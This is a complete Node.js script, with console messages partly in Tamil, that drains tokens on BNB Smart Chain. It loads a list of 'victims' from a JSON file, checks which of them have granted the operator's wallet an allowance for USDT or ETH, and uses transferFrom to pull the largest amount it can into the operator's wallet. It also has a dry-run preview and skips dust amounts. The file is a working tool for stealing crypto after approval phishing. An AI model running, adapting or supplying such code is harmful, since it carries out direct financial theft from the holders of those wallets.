require('dotenv').config();
const fs = require('fs');
const path = require('path');
const { JsonRpcProvider, Wallet, Contract, formatUnits } = require('ethers');

const DRY = process.argv.includes('--dry');
if (!process.env.PRIVATE_KEY) { console.log('PRIVATE_KEY .env-ல இல்ல'); process.exit(1); }

const RPC = process.env.BSC_RPC_URL || 'https://bsc-dataseed.binance.org/';
const provider = new JsonRpcProvider(RPC, 56, { staticNetwork: true });
const wallet = new Wallet(process.env.PRIVATE_KEY, provider);

const TOKENS = [
  { addr: '0x55d398326f99059fF775485246999027B3197955', dec: 18, sym: 'USDT', min: 5n * 10n ** 17n },
  { addr: '0x2170Ed0880ac9A755fd29B2688956BD959F933F8', dec: 18, sym: 'ETH',  min: 5n * 10n ** 14n }
];

const ABI = [
  'function balanceOf(address) view returns (uint256)',
  'function allowance(address,address) view returns (uint256)',
  'function transferFrom(address,address,uint256) returns (bool)'
];

(async () => {
  const file = path.join(__dirname, 'data', 'victims.json');
  if (!fs.existsSync(file)) { console.log('no data/victims.json'); return; }
  const victims = JSON.parse(fs.readFileSync(file, 'utf8'));
  if (!victims.length) { console.log('list காலி'); return; }

  const gas = await provider.getBalance(wallet.address);
  console.log(`${victims.length} targets · ${DRY ? 'DRY RUN' : 'LIVE'} · operator ${wallet.address}`);
  console.log(`gas: ${formatUnits(gas, 18)} BNB\n`);
  if (!DRY && gas < 10n ** 15n) { console.log('gas கம்மி — நிறுத்துறேன்'); return; }

  let moved = 0;
  for (const v of victims) {
    for (const t of TOKENS) {
      try {
        const c = new Contract(t.addr, ABI, wallet);
        const allow = await c.allowance(v, wallet.address);
        if (allow === 0n) { console.log(`  skip ${t.sym} ${v} (no allowance)`); continue; }

        const bal = await c.balanceOf(v);
        if (bal === 0n) continue;

        const out = bal < allow ? bal : allow;
        if (out < t.min) { console.log(`  skip ${t.sym} ${v} (dust)`); continue; }

        if (DRY) { console.log(`  would move ${formatUnits(out, t.dec)} ${t.sym} from ${v}`); continue; }

        const tx = await c.transferFrom(v, wallet.address, out);
        console.log(`  ${t.sym} ${formatUnits(out, t.dec)} ← ${v}  ${tx.hash}`);
        await tx.wait();
        moved++;
      } catch (e) {
        console.log(`  fail ${t.sym} ${v}: ${e.shortMessage || e.message}`);
      }
    }
  }
  console.log(`\ndone · ${moved} transfers`);
})();